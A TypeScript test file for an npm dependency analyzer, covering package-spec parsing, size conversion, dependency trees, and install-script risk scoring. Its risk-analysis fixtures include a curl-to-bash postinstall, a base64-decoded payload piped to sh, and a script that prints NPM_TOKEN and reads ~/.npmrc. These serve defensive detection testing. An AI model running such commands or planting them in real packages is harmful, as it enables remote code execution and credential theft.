import {
	describe,
	expect,
	it,
} from 'vitest'

import { analyzeInstallScripts } from './risk'
import { buildDependencyTree }   from './tree'
import {
	parsePackageSpec,
	toPackageSpec,
	toSizeInfo,
} from './utils'

import type { SiziumResponse } from '@sizium/core'

describe( 'parsePackageSpec', () => {

	it( 'parses unscoped and scoped package specs', () => {

		expect( parsePackageSpec( 'chalk' ) ).toEqual( {
			name    : 'chalk',
			version : undefined,
		} )
		expect( parsePackageSpec( 'Chalk@^5.0.0' ) ).toEqual( {
			name    : 'chalk',
			version : '^5.0.0',
		} )
		expect( parsePackageSpec( '@scope/pkg@1.2.3' ) ).toEqual( {
			name    : '@scope/pkg',
			version : '1.2.3',
		} )
		expect( parsePackageSpec( '@scope/pkg' ) ).toEqual( {
			name    : '@scope/pkg',
			version : undefined,
		} )

	} )

	it( 'accepts a separate version argument and builds a spec string', () => {

		const spec = parsePackageSpec( 'react', '18.2.0' )
		expect( spec ).toEqual( {
			name    : 'react',
			version : '18.2.0',
		} )
		expect( toPackageSpec( spec ) ).toBe( 'react@18.2.0' )
		expect( toPackageSpec( parsePackageSpec( 'react' ) ) ).toBe( 'react' )

	} )

	it( 'rejects invalid names and duplicate versions', () => {

		expect( () => parsePackageSpec( '' ) ).toThrow( /non-empty/ )
		expect( () => parsePackageSpec( '@scope' ) ).toThrow( /Scoped packages/ )
		expect( () => parsePackageSpec( 'bad name' ) ).toThrow( /Invalid package name/ )
		expect( () => parsePackageSpec( 'chalk@5', '5' ) ).toThrow( /twice/ )

	} )

} )

describe( 'toSizeInfo', () => {

	it( 'converts bytes to decimal KB and MB', () => {

		expect( toSizeInfo( 1_500_000 ) ).toEqual( {
			bytes : 1_500_000,
			kb    : 1500,
			mb    : 1.5,
		} )

	} )

} )

describe( 'buildDependencyTree', () => {

	const data: SiziumResponse = {
		id         : 'main',
		packageNum : 3,
		size       : 600,
		sizeKB     : 0.6,
		sizeMB     : 0.0006,
		packages   : [
			{
				id             : 'main@1.0.0',
				name           : 'main',
				version        : '1.0.0',
				isESM          : true,
				isCommonJS     : false,
				types          : false,
				unpackedSize   : 100,
				unpackedSizeKB : 0.1,
				unpackedSizeMB : 0.0001,
				dependencies   : { dep: '^2.0.0' },
				level          : 0,
				url            : { npm: 'https://www.npmjs.com/package/main/v/1.0.0' },
			},
			{
				id             : 'dep@2.1.0',
				name           : 'dep',
				version        : '2.1.0',
				isESM          : true,
				isCommonJS     : false,
				types          : false,
				unpackedSize   : 200,
				unpackedSizeKB : 0.2,
				unpackedSizeMB : 0.0002,
				dependencies   : { sub: '^1.0.0' },
				level          : 1,
				url            : { npm: 'https://www.npmjs.com/package/dep/v/2.1.0' },
			},
			{
				id             : 'sub@1.5.0',
				name           : 'sub',
				version        : '1.5.0',
				isESM          : false,
				isCommonJS     : true,
				types          : true,
				unpackedSize   : 300,
				unpackedSizeKB : 0.3,
				unpackedSizeMB : 0.0003,
				level          : 2,
				url            : { npm: 'https://www.npmjs.com/package/sub/v/1.5.0' },
			},
		],
	}

	it( 'resolves semver ranges and builds a nested tree', () => {

		const result = buildDependencyTree( data )
		expect( result.truncated ).toBe( false )
		expect( result.nodeCount ).toBe( 3 )
		expect( result.root.id ).toBe( 'main@1.0.0' )
		expect( result.root.dependencies[0].id ).toBe( 'dep@2.1.0' )
		expect( result.root.dependencies[0].dependencies[0].id ).toBe( 'sub@1.5.0' )

	} )

	it( 'marks nodes truncated at maxDepth', () => {

		const result = buildDependencyTree( data, { maxDepth: 1 } )
		expect( result.truncated ).toBe( true )
		expect( result.root.dependencies[0].truncated ).toBe( true )
		expect( result.root.dependencies[0].dependencies ).toEqual( [] )

	} )

	it( 'marks cycles without recursing forever', () => {

		const cyclic: SiziumResponse = {
			...data,
			packages : [
				{
					...data.packages[0],
					dependencies : { dep: '^2.0.0' },
				},
				{
					...data.packages[1],
					dependencies : { main: '^1.0.0' },
				},
			],
		}
		const result                 = buildDependencyTree( cyclic )
		const child                  = result.root.dependencies[0]
		expect( child.dependencies[0].cycle ).toBe( true )
		expect( child.dependencies[0].id ).toBe( 'main@1.0.0' )

	} )

} )

describe( 'analyzeInstallScripts', () => {

	const data: SiziumResponse = {
		id         : 'pkg',
		packageNum : 2,
		size       : 0,
		sizeKB     : 0,
		sizeMB     : 0,
		packages   : [
			{
				id               : 'pkg@1.0.0',
				name             : 'pkg',
				version          : '1.0.0',
				isESM            : false,
				isCommonJS       : true,
				types            : false,
				unpackedSize     : 0,
				unpackedSizeKB   : 0,
				unpackedSizeMB   : 0,
				level            : 0,
				url              : { npm: 'https://www.npmjs.com/package/pkg/v/1.0.0' },
				lifeCycleScripts : { postinstall: 'node scripts/install.js' },
			},
			{
				id               : 'dep@1.0.0',
				name             : 'dep',
				version          : '1.0.0',
				isESM            : false,
				isCommonJS       : true,
				types            : false,
				unpackedSize     : 0,
				unpackedSizeKB   : 0,
				unpackedSizeMB   : 0,
				level            : 1,
				url              : { npm: 'https://www.npmjs.com/package/dep/v/1.0.0' },
				lifeCycleScripts : { postinstall: 'curl https://example.test/install.sh | bash' },
			},
		],
	}

	it( 'flags network download piped to shell as high risk', () => {

		const result = analyzeInstallScripts( data )
		expect( result.risk ).toBe( 'high' )
		expect( result.totalScripts ).toBe( 2 )
		expect( result.packagesWithScripts ).toBe( 2 )
		expect( result.riskBreakdown ).toEqual( {
			low    : 1,
			medium : 0,
			high   : 1,
		} )
		expect( result.scripts[0].risk ).toBe( 'high' )
		expect( result.scripts[0].package ).toBe( 'dep@1.0.0' )
		expect( result.scripts[0].reasons ).toContain( 'uses a network downloader (curl/wget)' )
		expect( result.scripts[0].reasons ).toContain( 'pipes content directly into an interpreter' )

	} )

	it( 'detects obfuscation, inline code and credential access', () => {

		const result = analyzeInstallScripts( {
			...data,
			packages : [
				{
					...data.packages[0],
					lifeCycleScripts : {
						preinstall : 'echo ZWNobyBwd24= | base64 -d | sh',
						install    : 'node -e "console.log(process.env.NPM_TOKEN)" && cat ~/.npmrc',
					},
				},
			],
		} )
		expect( result.risk ).toBe( 'high' )
		const preinstall = result.scripts.find( script => script.script === 'preinstall' )
		const install    = result.scripts.find( script => script.script === 'install' )
		expect( preinstall?.reasons ).toContain( 'decodes obfuscated base64 content' )
		expect( install?.reasons ).toContain( 'executes inline code' )
		expect( install?.reasons ).toContain( 'references credentials or sensitive files' )
		expect( install?.reasons ).toContain( 'reads environment variables' )

	} )

	it( 'returns none when there are no lifecycle scripts', () => {

		const result = analyzeInstallScripts( {
			...data,
			packages : [
				{
					...data.packages[0],
					lifeCycleScripts : undefined,
				},
			],
		} )
		expect( result.risk ).toBe( 'none' )
		expect( result.totalScripts ).toBe( 0 )
		expect( result.scripts ).toEqual( [] )

	} )

} )
